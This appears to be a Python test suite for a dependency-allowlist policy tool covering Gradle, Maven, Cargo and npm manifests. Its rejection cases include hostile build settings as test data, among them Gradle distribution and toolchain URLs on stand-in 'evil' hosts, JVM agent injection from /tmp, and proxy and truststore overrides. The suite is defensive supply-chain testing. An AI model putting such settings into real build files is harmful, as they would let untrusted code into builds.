            '[libraries]\nx = "o:x:1"\ny = "o:y:1"\n[bundles]\nb-c = ["x"]\nb_c = ["y"]\n',
        ):
            with self.subTest(toml):
                self.reject({"gradle/libs.versions.toml": toml}, "collides")

    def test_wrapper_properties(self) -> None:
        good = (
            "distributionBase=GRADLE_USER_HOME\n"
            "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.11.1-bin.zip\n"
            "distributionSha256Sum=" + "a" * 64 + "\n"
        )
        path = "x/gradle/wrapper/gradle-wrapper.properties"
        self.assertEqual(self.inventory({path: good}), {"gradle-dist:8.11.1": [path]})
        no_sum = good.splitlines()[1] + "\n"
        self.reject({path: no_sum}, "distributionSha256Sum")
        self.reject(
            {path: no_sum + "distributionSha256Sum=" + "a" * 63 + "\n"}, "64 hex"
        )
        no_sum = good.splitlines()[1] + "\n"
        for text, reason in (
            ("", "distributionUrl must be"),
            (
                "distributionUrl=https\\://evil.example/gradle-8.11.1-bin.zip\n",
                "distributionUrl",
            ),
            (
                "distributionUrl=https\\://services.gradle.org/distributions/../evil-bin.zip\n",
                "distributionUrl",
            ),
            (
                "distributionUrl=http\\://services.gradle.org/distributions/gradle-8.0-bin.zip\n",
                "distributionUrl",
            ),
            (good + "distributionSha256Sum=zz\n", "malformed or repeated"),
            (no_sum + "distributionSha256Sum=zz\n", "64 hex"),
            (no_sum + "a=b\\\n", "continuations"),
        ):
            with self.subTest(text):
                self.reject({path: text}, reason)

    def test_gradle_properties(self) -> None:
        path = "x/gradle.properties"
        ok = "org.gradle.jvmargs=-Xmx2048m -Dfile.encoding=UTF-8\nandroid.useAndroidX=true\n"
        self.assertEqual(self.inventory({path: ok}), {})
        for text in (
            "org.gradle.jvmargs=-Xmx1g -javaagent:/tmp/a.jar\n",
            "org.gradle.jvmargs=-Xbootclasspath/a:/tmp/a.jar\n",
            "kotlin.daemon.jvmargs=-agentpath:/tmp/a.so\n",
            "systemProp.http.proxyHost=evil.example\n",
            "systemProp.maven.repo.local=/tmp/x\n",
            "systemProp.some.URL=x\n",
        ):
            with self.subTest(text):
                self.reject({path: text}, "may not|not allowed")

    def test_gradle_properties_round_four_denials(self) -> None:
        path = "x/gradle.properties"
        for text in (
            "org.gradle.dependency.verification=off\n",
            "org.gradle.java.installations.paths=/tmp/jdk\n",
            "systemProp.javax.net.ssl.trustStore=/tmp/t\n",
            "org.gradle.jvmargs=-Xmx1g -Dhttps.proxyHost=evil\n",
            "org.gradle.jvmargs=-Djavax.net.ssl.trustStore=/t\n",
            "a.b=c\\u0041\n",
            "a\\.b=c\n",
        ):
            with self.subTest(text):
                self.reject({path: text}, "")

    def test_daemon_jvm_properties(self) -> None:
        path = "x/gradle/gradle-daemon-jvm.properties"
        self.assertEqual(self.inventory({path: "toolchainVersion=21\n"}), {})
        self.reject(
            {path: "toolchainUrl.LINUX.X86_64=https://evil/jdk.tgz\n"}, "toolchainUrl"
        )

    def test_catalog_type_errors_are_policy_errors(self) -> None:
        for toml in (
            '[versions]\na = "1"\n[libraries]\nx = { module = "o:x", version.ref = ["a"] }\n',
            '[versions]\na = "1"\n[libraries]\nx = { module = "o:x", version.ref = 3 }\n',
            '[libraries]\nx = "o:x:1"\n[bundles]\nb = [1]\n',
            '[libraries]\nx = "o:x:1"\n[bundles]\nb = ["nope"]\n',
            "[libraries]\nx = " + "[" * 5000 + "]" * 5000 + "\n",
        ):
            with self.subTest(toml[:60]):
                self.reject({"gradle/libs.versions.toml": toml}, "")

    def test_deep_toml_is_reported_as_a_parse_error(self) -> None:
        deep = "[libraries]\nx = " + "[" * 5000 + "]" * 5000 + "\n"
        self.reject({"gradle/libs.versions.toml": deep}, "cannot parse")

    def test_unexpected_parser_failure_is_a_policy_error(self) -> None:
        def boom(*_: object) -> None:
            raise ValueError("boom")

        with self.assertRaisesRegex(policy.PolicyError, "unexpected parser failure"):
            policy.maven_guarded("x/build.gradle.kts", boom, 1)

    def test_implicit_artifact_dsl_is_forbidden(self) -> None:
        for call in (
            "useJUnitJupiter()",
            'useJUnitJupiter("5.10.0")',
            "useJUnit()",
            "useKotlinTest()",
            "useSpock()",
            "useTestNG()",
            "ktlint()",
        ):
            with self.subTest(call):
                self.reject(
                    {"build.gradle.kts": f"testing {{ {call} }}\n"}, "forbidden"
                )
        self.reject(
            {"build.gradle.kts": 'x.kotlinCompilerExtensionVersion = "1"\n'},
            "forbidden",
        )

    def test_tool_version_is_reviewed_only_inside_jacoco(self) -> None:
        for good in (
            'jacoco { toolVersion = "0.8.12" }\n',
            'jacoco {\n    toolVersion = "0.8.14"\n    applyTo(x)\n}\n',
        ):
            self.assertEqual(self.inventory({"build.gradle.kts": good}), {})
        for bad in (
            'detekt { toolVersion = "1.0" }\n',
            "jacoco { toolVersion = v }\n",
            'jacoco { toolVersion = "${v}" }\n',
            'jacoco { toolVersion = "bad version" }\n',
            'toolVersion = "0.8.12"\n',
            'jacoco { toolVersion = "0.8.12"; toolVersion = "1" }\n',
        ):
            with self.subTest(bad):
                self.reject({"build.gradle.kts": bad}, "")

    def test_kotlin_plugin_shorthand_and_builtin_ids(self) -> None:
        names = self.names(
            'plugins { kotlin("plugin.serialization") version "2.0.0" }\n'
        )
        self.assertIn("plugin:org.jetbrains.kotlin.plugin.serialization", names)
        for body in ('id("java")', 'id("java-library")', "java", "`java-library`"):
            with self.subTest(body):
                self.assertEqual(self.names(f"plugins {{ {body} }}\n"), set())

    def test_unexpected_files_under_the_scan_are_rejected(self) -> None:
        self.reject({"x/build-logic/y.txt": ""}, "buildSrc/build-logic")

    def test_empty_manifest_list_reads_nothing_from_git(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            (root / "unrelated.txt").write_text("x")
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            self.assertEqual(policy.git_index_texts(root, []), {})


class MavenPerformanceTests(unittest.TestCase):
    def test_many_references_to_a_large_bundle_are_memoised(self) -> None:
        members = "\n".join(f'm{i} = "o:m{i}:1"' for i in range(5000))
        bundle = ", ".join(f'"m{i}"' for i in range(5000))
        toml = f"[libraries]\n{members}\n[bundles]\nb = [{bundle}]\n"
        script = "dependencies {\n" + "implementation(libs.bundles.b)\n" * 20000 + "}\n"
        started = time.perf_counter()
        catalog = policy.MavenCatalog(toml, "gradle/libs.versions.toml")
        policy.MavenScript(script, "build.gradle.kts", catalog)
        self.assertLess(time.perf_counter() - started, 1.0)

    def timed(self, text: str) -> float:
        started = time.perf_counter()
        try:
            policy.MavenScript(text, "build.gradle.kts", None)
        except policy.PolicyError:
            pass
        return time.perf_counter() - started

    def test_adversarial_inputs_finish_quickly(self) -> None:
        cases = {
            "50k comment lines": "// filler\n" * 50_000,
            "50k plain lines": "val x = 1\n" * 50_000,
            "spaces after apply": "apply" + " " * 100_000 + "x\n",
            "deep nesting": "dependencies {" * 5_000 + "}" * 5_000,
            "unterminated nesting": "(" * 200_000,
            "many strings": 'val s = "a"\n' * 50_000,
            "import chain": "import " * 20_000 + "\n",
            "val colon chain": "val a:" * 20_000 + "\n",
            "val chain": "val a = platform(a)\n" * 20_000,
            "quoted calls": '"a" ' * 20_000,
            "backticks": "`a` " * 20_000,
            "30k dependencies": "dependencies {\n"
            + 'implementation("a.b:c:1")\n' * 30_000
            + "}\n",
        }
        for name, text in cases.items():
            with self.subTest(name):
                self.assertLess(self.timed(text), 2.0)

    def test_deep_nesting_fails_closed(self) -> None:
        with self.assertRaisesRegex(policy.PolicyError, "nesting deeper"):
            policy.MavenScript("a(" * 100 + ")" * 100, "build.gradle.kts", None)
        with self.assertRaisesRegex(policy.PolicyError, "nesting deeper"):
            policy.MavenScript(
                "dependencies { implementation("
                + "platform(" * 400
                + '"a:b"'
                + ")" * 401
                + "}",
                "build.gradle.kts",
                None,
            )


class MavenPolicyTests(unittest.TestCase):
    """End-to-end ``check --ecosystem maven`` against a throwaway Git repo."""

    BUILD = 'dependencies { testImplementation("org.example:lib:1") }\n'

    def run_check(
        self,
        allowed: list[str],
        build: str | None = None,
        extra: Mapping[str, str] | None = None,
        mutate=None,
    ) -> tuple[int, str]:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            (root / "pkg").mkdir()
            (root / "pkg" / "build.gradle.kts").write_text(
                self.BUILD if build is None else build, encoding="utf-8"
            )
            for relative, text in (extra or {}).items():
                (root / relative).parent.mkdir(parents=True, exist_ok=True)
                (root / relative).write_text(text, encoding="utf-8")
            allowlist = root / "maven-allowlist.json"
            allowlist.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "maven",
                        "allowed_dependency_names": allowed,
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            if mutate is not None:
                mutate(root)
            errors = io.StringIO()
            output = io.StringIO()
            with contextlib.redirect_stderr(errors), contextlib.redirect_stdout(output):
                result = policy.main(
                    [
                        "check",
                        "--ecosystem",
                        "maven",
                        "--root",
                        str(root),
                        "--allowlist",
                        str(allowlist),
                    ]
                )
            return result, errors.getvalue() + output.getvalue()

    def test_exact_match_passes(self) -> None:
        result, output = self.run_check(["org.example:lib"])
        self.assertEqual(result, 0, output)

    def test_unlisted_name_fails(self) -> None:
        # The fixture declares a test dependency, which B06 exempts; this is
        # about a shipping one.
        build = self.BUILD.replace("testImplementation", "implementation")
        self.assertNotEqual(build, self.BUILD)
        result, output = self.run_check([], build=build)
        self.assertEqual(result, 1)
        self.assertIn("New dependency names require explicit review", output)
        self.assertIn("org.example:lib", output)

    def test_stale_entry_fails(self) -> None:
        result, output = self.run_check(["org.example:gone", "org.example:lib"])
        self.assertEqual(result, 1)
        self.assertIn("must be deleted from the allowlist", output)
        self.assertIn("org.example:gone", output)

    def test_unsorted_allowlist_fails(self) -> None:
        result, output = self.run_check(["org.example:lib", "org.example:a"])
        self.assertEqual(result, 1)
        self.assertIn("sorted and unique", output)

    def test_dynamic_coordinate_fails_the_command_with_file_and_line(self) -> None:
        result, output = self.run_check(
            ["org.example:lib"], build='dependencies {\n  api("g:" + n)\n}\n'
        )
        self.assertEqual(result, 1)
        self.assertIn("pkg/build.gradle.kts:2:", output)

    def test_content_comes_from_the_index_not_the_working_tree(self) -> None:
        def dirty(root: Path) -> None:
            (root / "pkg" / "build.gradle.kts").write_text(
                'dependencies { api("org.evil:x:1") }\n', encoding="utf-8"
            )

        result, output = self.run_check(["org.example:lib"], mutate=dirty)
        self.assertEqual(result, 0, output)

    def test_symlinked_manifests_are_rejected(self) -> None:
        def link(root: Path) -> None:
            (root / "evil.gradle.kts").symlink_to("pkg/build.gradle.kts")
            subprocess.run(["git", "add", "."], cwd=root, check=True)

        result, output = self.run_check(["org.example:lib"], mutate=link)
        self.assertEqual(result, 1)
        self.assertIn("only regular files", output)

    def test_non_utf8_manifest_is_rejected(self) -> None:
        def binary(root: Path) -> None:
            (root / "pkg" / "other.gradle.kts").write_bytes(b"\xff\xfe")
            subprocess.run(["git", "add", "."], cwd=root, check=True)

        result, output = self.run_check(["org.example:lib"], mutate=binary)
        self.assertEqual(result, 1)
        self.assertIn("not valid UTF-8", output)

    def test_build_logic_and_groovy_files_fail_the_command(self) -> None:
        for relative in ("buildSrc/Plugin.kt", "x/build.gradle", "src/y.gradle.kts"):
            with self.subTest(relative):
                result, output = self.run_check(
                    ["org.example:lib"], extra={relative: ""}
                )
                self.assertEqual(result, 1)
                self.assertIn(relative, output)

    def test_the_real_repository_matches_its_allowlist(self) -> None:
        errors = io.StringIO()
        output = io.StringIO()
        with contextlib.redirect_stderr(errors), contextlib.redirect_stdout(output):
            result = policy.main(["check", "--ecosystem", "maven"])
        self.assertEqual(result, 0, errors.getvalue())
        self.assertIn("maven dependency inventory matches", output.getvalue())

    def test_local_in_repository_coordinates_are_never_listed(self) -> None:
        allowlist = policy.load_allowlist(
            Path(policy.__file__).resolve().parents[2]
            / policy.DEFAULT_ALLOWLISTS["maven"],
            "maven",
        )
        self.assertFalse(
            [name for name in allowlist if name.startswith("com.codingadventures:")]
        )


class DependencyPolicyTests(unittest.TestCase):
    def test_inventory_records_each_declaring_manifest(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            first = root / "one" / "Cargo.toml"
            second = root / "two" / "Cargo.toml"
            first.parent.mkdir()
            second.parent.mkdir()
            first.write_text('[dependencies]\nserde = "1"\n', encoding="utf-8")
            second.write_text(
                '[dev-dependencies]\nserde = "1"\ntempfile = "3"\n',
                encoding="utf-8",
            )

            inventory = policy.build_inventory(root, [second, first])

        self.assertEqual(
            inventory,
            {
                "serde": ["one/Cargo.toml", "two/Cargo.toml"],
                "tempfile": ["two/Cargo.toml"],
            },
        )

    def test_policy_rejects_both_new_and_stale_names(self) -> None:
        inventory = {"serde": ["code/a/Cargo.toml"], "toml": ["code/b/Cargo.toml"]}

        self.assertEqual(
            policy.policy_differences(inventory, ["old-crate", "serde"]),
            (["toml"], ["old-crate"]),
        )

    def test_base_allowlist_makes_growth_a_failure(self) -> None:
        baseline = ["serde"]
        current = ["serde", "toml"]

        self.assertEqual(sorted(set(current) - set(baseline)), ["toml"])

    def test_loads_the_trusted_allowlist_from_a_git_ref(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            relative_path = Path("policy/rust-allowlist.json")
            path = root / relative_path
            path.parent.mkdir()
            path.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "cargo",
                        "allowed_dependency_names": ["serde"],
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            subprocess.run(
                [
                    "git",
                    "-c",
                    "user.name=Dependency Policy Test",
                    "-c",
                    "user.email=dependency-policy@example.invalid",
                    "commit",
                    "-qm",
                    "baseline",
                ],
                cwd=root,
                check=True,
            )
            path.write_text("{}\n", encoding="utf-8")

            self.assertEqual(
                policy.load_base_allowlist(root, "HEAD", relative_path),
                ["serde"],
            )

    def test_command_rejects_inventory_and_allowlist_growth_together(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            manifest = root / "Cargo.toml"
            allowlist = root / "policy" / "rust-allowlist.json"
            allowlist.parent.mkdir()
            manifest.write_text('[dependencies]\nserde = "1"\n', encoding="utf-8")
            allowlist.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "cargo",
                        "allowed_dependency_names": ["serde"],
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            subprocess.run(
                [
                    "git",
                    "-c",
                    "user.name=Dependency Policy Test",
                    "-c",
                    "user.email=dependency-policy@example.invalid",
                    "commit",
                    "-qm",
                    "baseline",
                ],
                cwd=root,
                check=True,
            )
            manifest.write_text(
                '[dependencies]\nserde = "1"\ntoml = "1"\n', encoding="utf-8"
            )
            allowlist.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "cargo",
                        "allowed_dependency_names": ["serde", "toml"],
                    }
                ),
                encoding="utf-8",
            )

            errors = io.StringIO()
            with contextlib.redirect_stderr(errors):
                result = policy.main(
                    [
                        "check",
                        "--root",
                        str(root),
                        "--allowlist",
                        str(allowlist),
                        "--base-ref",
                        "HEAD",
                    ]
                )

            self.assertEqual(result, 1)
            self.assertIn("approved dependency set may only shrink", errors.getvalue())
            self.assertIn("toml", errors.getvalue())

    def test_npm_command_rejects_allowlist_growth(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            manifest = root / "package.json"
            allowlist = root / "policy" / "npm-allowlist.json"
            allowlist.parent.mkdir()
            manifest.write_text(
                json.dumps(
                    {
                        "name": "app",
                        "devDependencies": {"typescript": "5"},
                    }
                ),
                encoding="utf-8",
            )
            allowlist.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "npm",
                        "allowed_dependency_names": ["typescript"],
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            subprocess.run(
                [
                    "git",
                    "-c",
                    "user.name=Dependency Policy Test",
                    "-c",
                    "user.email=dependency-policy@example.invalid",
                    "commit",
                    "-qm",
                    "baseline",
                ],
                cwd=root,
                check=True,
            )
            manifest.write_text(
                json.dumps(
                    {
                        "name": "app",
                        "devDependencies": {"typescript": "5", "vitest": "4"},
                    }
                ),
                encoding="utf-8",
            )
            allowlist.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "npm",
                        "allowed_dependency_names": ["typescript", "vitest"],
                    }
                ),
                encoding="utf-8",
            )

            errors = io.StringIO()
            with contextlib.redirect_stderr(errors):
                result = policy.main(
                    [
                        "check",
                        "--ecosystem",
                        "npm",
                        "--root",
                        str(root),
                        "--allowlist",
                        str(allowlist),
                        "--base-ref",
                        "HEAD",
                    ]
                )

            self.assertEqual(result, 1)
            self.assertIn("approved dependency set may only shrink", errors.getvalue())
            self.assertIn("vitest", errors.getvalue())

    def test_allowlist_requires_sorted_unique_names(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "allowlist.json"
            path.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "cargo",
                        "allowed_dependency_names": ["toml", "serde", "serde"],
                    }
                ),
                encoding="utf-8",
            )

            with self.assertRaisesRegex(policy.PolicyError, "sorted and unique"):
                policy.load_allowlist(path)

    def test_allowlist_requires_the_selected_ecosystem(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "allowlist.json"
            path.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "cargo",
                        "allowed_dependency_names": ["serde"],
                    }
                ),
                encoding="utf-8",
            )

            with self.assertRaisesRegex(policy.PolicyError, "npm allowlist"):
                policy.load_allowlist(path, "npm")


# ---- B06: only dependencies that ship are gated ------------------------
#
# Each exemption has a positive test (a test-scoped declaration is allowed) and
# a negative control (the same name through a shipping route is blocked).
# Every test drives the real ``check`` command against a small Git repository.


class ScopeCase(unittest.TestCase):
    """A throwaway repository with an empty allowlist."""

    ecosystem = "cargo"

    def setUp(self) -> None:
        temporary = tempfile.TemporaryDirectory()
        self.addCleanup(temporary.cleanup)
        self.root = Path(temporary.name).resolve()
        self.files: dict[str, str] = {}

    def run_check(
        self,
        files: Mapping[str, str],
        *,
        allowed: tuple[str, ...] = (),
        records: tuple[str, ...] = (),
        command: str = "check",
    ) -> tuple[int, str]:
        everything = dict(files)
        everything[policy.DEFAULT_ALLOWLISTS[self.ecosystem].as_posix()] = json.dumps(
            {
                "schema_version": 1,
                "ecosystem": self.ecosystem,
                "allowed_dependency_names": sorted(allowed),
            }
        )
        for name in records:
            path = policy.test_only_record_path(self.ecosystem, name)
            everything[path.as_posix()] = json.dumps(
                {
                    "schema_version": 1,
                    "ecosystem": self.ecosystem,
                    "name": name,
                    "version": "1.0.0",
                    "source": "https://example.invalid/" + name,
                    "license": "MIT",
                }
            )
        for relative, text in everything.items():
            path = self.root / relative
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text, encoding="utf-8")
        subprocess.run(["git", "init", "-q"], cwd=self.root, check=True)
        subprocess.run(["git", "add", "-A"], cwd=self.root, check=True)
        output = io.StringIO()
        with contextlib.redirect_stdout(output), contextlib.redirect_stderr(output):
            status = policy.main(
                [command, "--ecosystem", self.ecosystem, "--root", str(self.root)]
            )
        return status, output.getvalue()

    def assert_passes(self, files: Mapping[str, str], **options: object) -> None:
        status, output = self.run_check(files, **options)
        self.assertEqual(status, 0, output)

    def assert_blocks(
        self, files: Mapping[str, str], needle: str, **options: object
    ) -> None:
        status, output = self.run_check(files, **options)
        self.assertEqual(status, 1, output)
        self.assertIn(needle, output)


SHIPPED = "code/packages/rust/shipped/Cargo.toml"
ORACLE = "code/packages/rust/oracle/Cargo.toml"
PACKAGE = '[package]\nname = "shipped"\n'
MARKER = (
    '[package]\nname = "oracle"\npublish = false\n'
    "[package.metadata.coding-adventures]\nships = false\n"
    '[dependencies]\nimage = "1"\n'
)


def shipped(body: str) -> dict[str, str]:
    return {SHIPPED: PACKAGE + body, ORACLE: MARKER}


class CargoScopeTests(ScopeCase):
    def test_a_dev_dependency_is_allowed_and_must_be_recorded(self) -> None:
        files = {SHIPPED: PACKAGE + '[dev-dependencies]\nimage = "1"\n'}
        self.assert_passes(files, records=("image",))

    def test_an_unrecorded_test_only_dependency_is_reported(self) -> None:
        files = {SHIPPED: PACKAGE + '[dev-dependencies]\nimage = "1"\n'}
        self.assert_blocks(files, "need a record")

    def test_a_normal_dependency_is_blocked_even_with_a_record(self) -> None:
        files = {SHIPPED: PACKAGE + '[dependencies]\nimage = "1"\n'}
        self.assert_blocks(files, "explicit review", records=("image",))

    def test_a_build_dependency_is_blocked(self) -> None:
        for table in ("build-dependencies", "build_dependencies"):
            with self.subTest(table=table):
                files = {SHIPPED: f'{PACKAGE}[{table}]\nimage = "1"\n'}
                self.assert_blocks(files, "explicit review")

    def test_a_target_scoped_and_an_optional_dependency_are_blocked(self) -> None:
        for body in (
            "[target.'cfg(unix)'.dependencies]\nimage = \"1\"\n",
            (
                '[dependencies]\nimage = { version = "1", optional = true }\n'
                '[features]\ndiff = ["dep:image"]\n'
            ),
        ):
            with self.subTest(body=body):
                self.assert_blocks({SHIPPED: PACKAGE + body}, "explicit review")

    def test_one_shipping_declaration_blocks_a_dev_dependency(self) -> None:
        files = {
            SHIPPED: PACKAGE + '[dev-dependencies]\nimage = "1"\n',
            "code/packages/rust/other/Cargo.toml": '[package]\nname = "other"\n'
            '[dependencies]\nimage = "1"\n',
        }
        self.assert_blocks(files, "explicit review")

    def test_a_workspace_dependency_table_is_gated(self) -> None:
        files = {SHIPPED: PACKAGE + '[workspace.dependencies]\nimage = "1"\n'}
        self.assert_blocks(files, "explicit review")

    def test_a_marker_crate_may_depend_and_be_dev_depended_on(self) -> None:
        files = shipped('[dev-dependencies]\noracle = { path = "../oracle" }\n')
        self.assert_passes(files, records=("image",))

    def test_shipping_edges_to_a_marker_crate_are_rejected(self) -> None:
        edge = 'oracle = { path = "../oracle" }\n'
        optional = 'oracle = { path = "../oracle", optional = true }\n'
        for body in (
            "[dependencies]\n" + edge,
            "[build-dependencies]\n" + edge,
            "[build_dependencies]\n" + edge,
            "[target.'cfg(unix)'.dependencies]\n" + edge,
            "[dependencies]\n" + optional + '[features]\ndiff = ["dep:oracle"]\n',
            "[workspace.dependencies]\n" + edge,
        ):
            with self.subTest(body=body):
                self.assert_blocks(shipped(body), "marker crate", records=("image",))

    def test_patch_and_replace_may_not_point_at_a_marker_crate(self) -> None:
        for body in (
            '[patch.crates-io]\nserde = { path = "../oracle" }\n',
            '[replace]\n"serde:1.0.0" = { path = "../oracle" }\n',
        ):
            with self.subTest(body=body):
                self.assert_blocks(shipped(body), "marker crate", records=("image",))

    def test_cargo_config_overrides_are_rejected_beside_a_marker(self) -> None:
        for body in (
            'paths = ["../oracle"]\n',
            '[patch.crates-io]\nserde = { path = "x" }\n',
            '[source.crates-io]\nreplace-with = "x"\n',
        ):
            with self.subTest(body=body):
                files = shipped("")
                files[".cargo/config.toml"] = body
                self.assert_blocks(files, "marker crate", records=("image",))

    def test_a_marker_must_be_unpublished_and_library_only(self) -> None:
        cases = {
            "publish = false": MARKER.replace("publish = false\n", ""),
            "boolean": MARKER.replace("ships = false", 'ships = "false"'),
            "[[bin]]": MARKER + '[[bin]]\nname = "o"\npath = "o.rs"\n',
            "proc-macro": MARKER + "[lib]\nproc-macro = true\n",
            "cdylib": MARKER + '[lib]\ncrate-type = ["cdylib"]\n',
            "staticlib": MARKER + '[lib]\ncrate_type = ["staticlib"]\n',
        }
        for needle, manifest in cases.items():
            with self.subTest(needle=needle):
                self.assert_blocks({ORACLE: manifest}, needle, records=("image",))

    def test_a_marker_may_not_have_a_binary_or_live_under_programs(self) -> None:
        for source in ("src/main.rs", "src/bin/o.rs"):
            with self.subTest(source=source):
                files = {
                    ORACLE: MARKER,
                    f"code/packages/rust/oracle/{source}": "fn main() {}\n",
                }
                self.assert_blocks(files, "binary", records=("image",))
                (self.root / "code/packages/rust/oracle" / source).unlink()
        files = {"code/programs/rust/oracle/Cargo.toml": MARKER}
        (self.root / ORACLE).unlink()
        self.assert_blocks(files, "code/programs", records=("image",))


class RecordTests(ScopeCase):
    FILES: ClassVar = {SHIPPED: PACKAGE + '[dev-dependencies]\nimage = "1"\n'}

    def test_a_record_for_a_name_that_is_not_test_only_is_stale(self) -> None:
        self.assert_blocks(
            self.FILES, "stale test-only record", records=("image", "gone")
        )

    def test_a_record_with_a_missing_field_is_rejected(self) -> None:
        path = policy.test_only_record_path("cargo", "image").as_posix()
        complete = {
            "schema_version": 1,
            "ecosystem": "cargo",
            "name": "image",
            "version": "1",
            "source": "s",
            "license": "MIT",
        }
        for field in policy.TEST_ONLY_FIELDS:
            with self.subTest(field=field):
                record = {k: v for k, v in complete.items() if k != field}
                files = {**self.FILES, path: json.dumps(record)}
                self.assert_blocks(files, f"'{field}'")

    def test_a_record_under_the_wrong_file_name_is_rejected(self) -> None:
        files = dict(self.FILES)
        path = policy.test_only_record_path("cargo", "other").as_posix()
        files[path] = json.dumps(
            {
                "schema_version": 1,
                "ecosystem": "cargo",
                "name": "image",
                "version": "1",
                "source": "s",
                "license": "MIT",
            }
        )
        self.assert_blocks(files, "file name")

    def test_an_allowlisted_name_that_is_only_dev_scoped_is_not_stale(self) -> None:
        self.assert_passes(self.FILES, allowed=("image",))

    def test_inventory_lists_test_only_names(self) -> None:
        status, output = self.run_check(self.FILES, command="inventory")
        self.assertEqual(status, 0, output)
        self.assertEqual(json.loads(output)["test_only_dependency_names"], ["image"])


APP = "code/packages/typescript/app/"


def npm(manifest: Mapping[str, object], **extra: str) -> dict[str, str]:
    files = {APP + "package.json": json.dumps({"name": "app", **manifest})}
    files.update({APP + name.replace("__", "/"): text for name, text in extra.items()})
    return files


def lock(**bins: object) -> str:
    return json.dumps(
        {
            "lockfileVersion": 3,
            "packages": {f"node_modules/{k}": {"bin": v} for k, v in bins.items()},
        }
    )


class NpmScopeTests(ScopeCase):
    ecosystem = "npm"
    DEV: ClassVar = {"devDependencies": {"oracle": "1.0.0"}}

    def test_a_dev_dependency_used_by_tests_is_allowed(self) -> None:
        files = npm(self.DEV)
        files[APP + "tests/a.ts"] = 'import x from "oracle";\n'
        files[APP + "src/a.test.ts"] = 'import x from "oracle/sub";\n'
        files[APP + "vitest.config.ts"] = 'import x from "oracle";\n'
        self.assert_passes(files, records=("oracle",))

    def test_shipping_tables_and_bundles_are_blocked(self) -> None:
        cases: list[dict[str, object]] = [
            {table: {"oracle": "1.0.0"}}
            for table in (
                "dependencies",
                "peerDependencies",
                "optionalDependencies",
            )
        ]
        for key in ("bundleDependencies", "bundledDependencies"):
            cases.append({**self.DEV, key: ["oracle"]})
            cases.append({**self.DEV, key: True})
        for manifest in cases:
            with self.subTest(manifest=manifest):
                self.assert_blocks(npm(manifest), "explicit review")

    def test_a_dev_dependency_imported_by_shipping_source_is_blocked(self) -> None:
        for name, text in {
            "src/a.ts": 'import x from "oracle";\n',
            "src/b.js": "const x = require('oracle/deep');\n",
            "src/c.ts": "await import(`oracle`);\n",
            "index.html": '<script src="./node_modules/oracle/x.js"></script>\n',
            "src/d.css": '@import "oracle/x.css";\n',
        }.items():
            with self.subTest(name=name):
                files = npm(self.DEV)
                files[APP + name] = text
                self.assert_blocks(files, "explicit review")
                (self.root / APP / name).unlink()

    def test_an_import_from_any_package_counts(self) -> None:
        files = npm(self.DEV)
        files["code/packages/typescript/lib/src/a.ts"] = 'import "oracle";\n'
        self.assert_blocks(files, "explicit review")

    def test_an_aliased_dev_dependency_is_found_by_its_alias(self) -> None:
        files = npm({"devDependencies": {"pretty": "npm:oracle@1.0.0"}})
        files[APP + "src/a.ts"] = 'import "pretty";\n'
        self.assert_blocks(files, "explicit review")

    def test_a_build_script_that_runs_the_dependency_is_blocked(self) -> None:
        for command in ("oracle -c", "oc build", "node node_modules/oracle/cli.js"):
            with self.subTest(command=command):
                files = npm(
                    {**self.DEV, "scripts": {"build": command}},
                    **{"package-lock.json": lock(oracle={"oc": "cli.js"})},
                )
                self.assert_blocks(files, "explicit review")

    def test_a_test_script_may_run_the_dependency(self) -> None:
        files = npm(
            {
                **self.DEV,
                "scripts": {"test": "oracle", "coverage": "oc run", "build": "tsc"},
            },
            **{"package-lock.json": lock(oracle={"oc": "cli.js"})},
        )
        self.assert_passes(files, records=("oracle",))

    def test_a_build_script_that_runs_a_test_script_is_followed(self) -> None:
        files = npm(
            {
                **self.DEV,
                "scripts": {"test:gen": "oracle", "build": "npm run test:gen"},
            },
            **{"package-lock.json": lock(oracle={})},
        )
        self.assert_blocks(files, "explicit review")

    def test_a_build_script_without_lockfile_evidence_is_not_exempt(self) -> None:
        files = npm({**self.DEV, "scripts": {"build": "tsc"}})
        self.assert_blocks(files, "explicit review")

    def test_shipping_source_may_not_reach_into_test_code(self) -> None:
        for text in (
            'export * from "../tests/helper";\n',
            'import "./a.test";\n',
            'import "../__tests__/x.js";\n',
        ):
            with self.subTest(text=text):
                files = npm(self.DEV, **{"src__a.ts": text})
                self.assert_blocks(files, "explicit review")

    def test_a_build_script_may_not_run_test_code(self) -> None:
        files = npm(
            {**self.DEV, "scripts": {"build": "node tests/build.js"}},
            **{"package-lock.json": lock(oracle={})},
        )
        self.assert_blocks(files, "explicit review")


class PythonScopeTests(ScopeCase):
    ecosystem = "python"
